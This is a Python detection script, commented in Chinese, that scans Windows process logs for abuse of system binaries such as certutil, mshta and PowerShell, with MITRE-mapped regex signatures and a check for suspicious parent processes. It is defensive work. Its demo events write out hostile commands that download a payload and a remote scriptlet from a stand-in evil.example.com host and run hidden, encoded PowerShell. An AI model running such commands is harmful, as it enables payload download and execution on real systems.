#!/usr/bin/env python3
"""离地攻击（LOLBin）检测 Agent。

监控进程创建日志中对合法 Windows 系统工具的可疑使用，
结合 LOLBAS 项目数据进行关联，标记异常的命令行模式
和父子进程关系。
"""

import argparse
import json
import os
import re
import sys
import datetime

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False


LOLBIN_SIGNATURES = {
    "certutil.exe": {
        "suspicious_args": [
            r"-urlcache", r"-split", r"-decode", r"-encode",
            r"-verifyctl", r"http[s]?://",
        ],
        "mitre": ["T1140", "T1105"],
        "description": "证书工具被滥用于文件下载/解码",
    },
    "mshta.exe": {
        "suspicious_args": [r"javascript:", r"vbscript:", r"http[s]?://", r"about:"],
        "mitre": ["T1218.005"],
        "description": "HTML 应用程序宿主被用于脚本执行",
    },
    "rundll32.exe": {
        "suspicious_args": [
            r"javascript:", r"shell32\.dll.*ShellExec_RunDLL",
            r"url\.dll.*FileProtocolHandler", r"advpack\.dll.*RegisterOCX",
        ],
        "mitre": ["T1218.011"],
        "description": "DLL 加载器被滥用于代理执行",
    },
    "regsvr32.exe": {
        "suspicious_args": [r"/s", r"/u", r"/i:http", r"scrobj\.dll"],
        "mitre": ["T1218.010"],
        "description": "COM 注册工具被滥用于脚本执行",
    },
    "msbuild.exe": {
        "suspicious_args": [r"\.xml$", r"\.csproj$", r"/p:", r"\.tmp"],
        "mitre": ["T1127.001"],
        "description": "构建工具被滥用于代码编译和执行",
    },
    "installutil.exe": {
        "suspicious_args": [r"/logfile=", r"/LogToConsole=false", r"/U"],
        "mitre": ["T1218.004"],
        "description": ".NET 安装工具被滥用于代码执行",
    },
    "bitsadmin.exe": {
        "suspicious_args": [r"/transfer", r"/create", r"/addfile", r"http[s]?://"],
        "mitre": ["T1197", "T1105"],
        "description": "BITS 服务被滥用于文件下载和持久化",
    },
    "wmic.exe": {
        "suspicious_args": [
            r"process\s+call\s+create", r"os\s+get", r"/node:",
            r"shadowcopy\s+delete",
        ],
        "mitre": ["T1047"],
        "description": "WMI 命令行被滥用于执行和侦察",
    },
    "cscript.exe": {
        "suspicious_args": [r"\.vbs", r"\.js", r"//E:jscript", r"//B"],
        "mitre": ["T1059.005", "T1059.007"],
        "description": "脚本宿主从异常位置执行 VBS/JS",
    },
    "powershell.exe": {
        "suspicious_args": [
            r"-enc\s+[A-Za-z0-9+/=]{20,}", r"-ExecutionPolicy\s+Bypass",
            r"-WindowStyle\s+Hidden", r"Invoke-Expression",
            r"IEX\s*\(", r"Net\.WebClient", r"DownloadString",
        ],
        "mitre": ["T1059.001"],
        "description": "PowerShell 使用混淆或下载加载器",
    },
}

SUSPICIOUS_PARENTS = {
    "winword.exe": "Office 应用程序派生子进程",
    "excel.exe": "Office 应用程序派生子进程",
    "outlook.exe": "邮件客户端派生子进程",
    "powerpnt.exe": "Office 应用程序派生子进程",
    "wmiprvse.exe": "WMI 提供程序执行子进程",
    "svchost.exe": "服务宿主派生意外子进程",
}


def analyze_process_event(process_name, command_line, parent_name=None):
    """分析进程创建事件，检测 LOLBin 滥用行为。"""
    findings = []
    proc_lower = process_name.lower()
    cmd_lower = command_line.lower() if command_line else ""

    sig = LOLBIN_SIGNATURES.get(proc_lower)
    if sig:
        matched_patterns = []
        for pattern in sig["suspicious_args"]:
            if re.search(pattern, cmd_lower, re.IGNORECASE):
                matched_patterns.append(pattern)
        if matched_patterns:
            findings.append({
                "type": "lolbin_abuse",
                "binary": proc_lower,
                "description": sig["description"],
                "mitre_techniques": sig["mitre"],
                "matched_patterns": matched_patterns,
                "command_line": command_line[:200],
                "severity": "HIGH",
            })

    if parent_name and parent_name.lower() in SUSPICIOUS_PARENTS:
        findings.append({
            "type": "suspicious_parent",
            "parent": parent_name.lower(),
            "child": proc_lower,
            "description": SUSPICIOUS_PARENTS[parent_name.lower()],
            "severity": "HIGH",
        })

    return findings


def scan_process_log(log_entries):
    """扫描进程创建日志条目列表。"""
    all_findings = []
    for entry in log_entries:
        findings = analyze_process_event(
            entry.get("process_name", ""),
            entry.get("command_line", ""),
            entry.get("parent_name"),
        )
        if findings:
            entry_result = {"event": entry, "findings": findings}
            all_findings.append(entry_result)
    return all_findings


def fetch_lolbas_data():
    """从 GitHub 获取 LOLBAS 项目数据。"""
    if not HAS_REQUESTS:
        return {"error": "未安装 requests 库"}
    url = "https://lolbas-project.github.io/api/lolbas.json"
    try:
        resp = requests.get(url, timeout=15)
        if resp.status_code == 200:
            data = resp.json()
            return {"count": len(data), "binaries": [d.get("Name", "") for d in data[:30]]}
        return {"error": f"HTTP {resp.status_code}"}
    except Exception as e:
        return {"error": str(e)}


def main():
    parser = argparse.ArgumentParser(
        description="检测离地攻击（LOLBin）"
    )
    parser.add_argument("--log-file", help="包含进程创建事件的 JSON 文件")
    parser.add_argument("--fetch-lolbas", action="store_true", help="获取 LOLBAS 项目数据")
    parser.add_argument("--output", "-o", help="输出 JSON 报告路径")
    args = parser.parse_args()

    print("[*] 离地攻击检测 Agent")
    print(f"    监控的 LOLBin 数量：{len(LOLBIN_SIGNATURES)}")

    report = {"timestamp": datetime.datetime.utcnow().isoformat() + "Z"}

    if args.fetch_lolbas:
        lolbas = fetch_lolbas_data()
        report["lolbas_project"] = lolbas
        print(f"[*] LOLBAS 数据：{lolbas}")

    if args.log_file and os.path.isfile(args.log_file):
        with open(args.log_file) as f:
            events = json.load(f)
        results = scan_process_log(events)
        report["findings"] = results
        print(f"[*] 已分析事件：{len(events)}")
        print(f"[*] 可疑发现：{len(results)}")
    else:
        demo_events = [
            {"process_name": "certutil.exe",
             "command_line": "certutil.exe -urlcache -split -f https://evil.example.com/payload.exe C:\\temp\\payload.exe",
             "parent_name": "cmd.exe"},
            {"process_name": "mshta.exe",
             "command_line": "mshta.exe javascript:a=GetObject('script:https://evil.example.com/s.sct')",
             "parent_name": "winword.exe"},
            {"process_name": "powershell.exe",
             "command_line": "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -enc SQBFAFgA...",
             "parent_name": "excel.exe"},
            {"process_name": "notepad.exe",
             "command_line": "notepad.exe C:\\Users\\admin\\notes.txt",
             "parent_name": "explorer.exe"},
        ]
        results = scan_process_log(demo_events)
        report["findings"] = results
        print(f"\n[演示] 已分析 {len(demo_events)} 条进程事件")
        for r in results:
            for f in r["findings"]:
                print(f"  [!] {f['type']}: {f['binary'] if 'binary' in f else f.get('child','')} "
                      f"- {f['description']}")

    if args.output:
        with open(args.output, "w") as f:
            json.dump(report, f, indent=2)

    print(json.dumps({"lolbins_monitored": len(LOLBIN_SIGNATURES),
                       "findings": len(report.get("findings", []))}, indent=2))


if __name__ == "__main__":
    main()
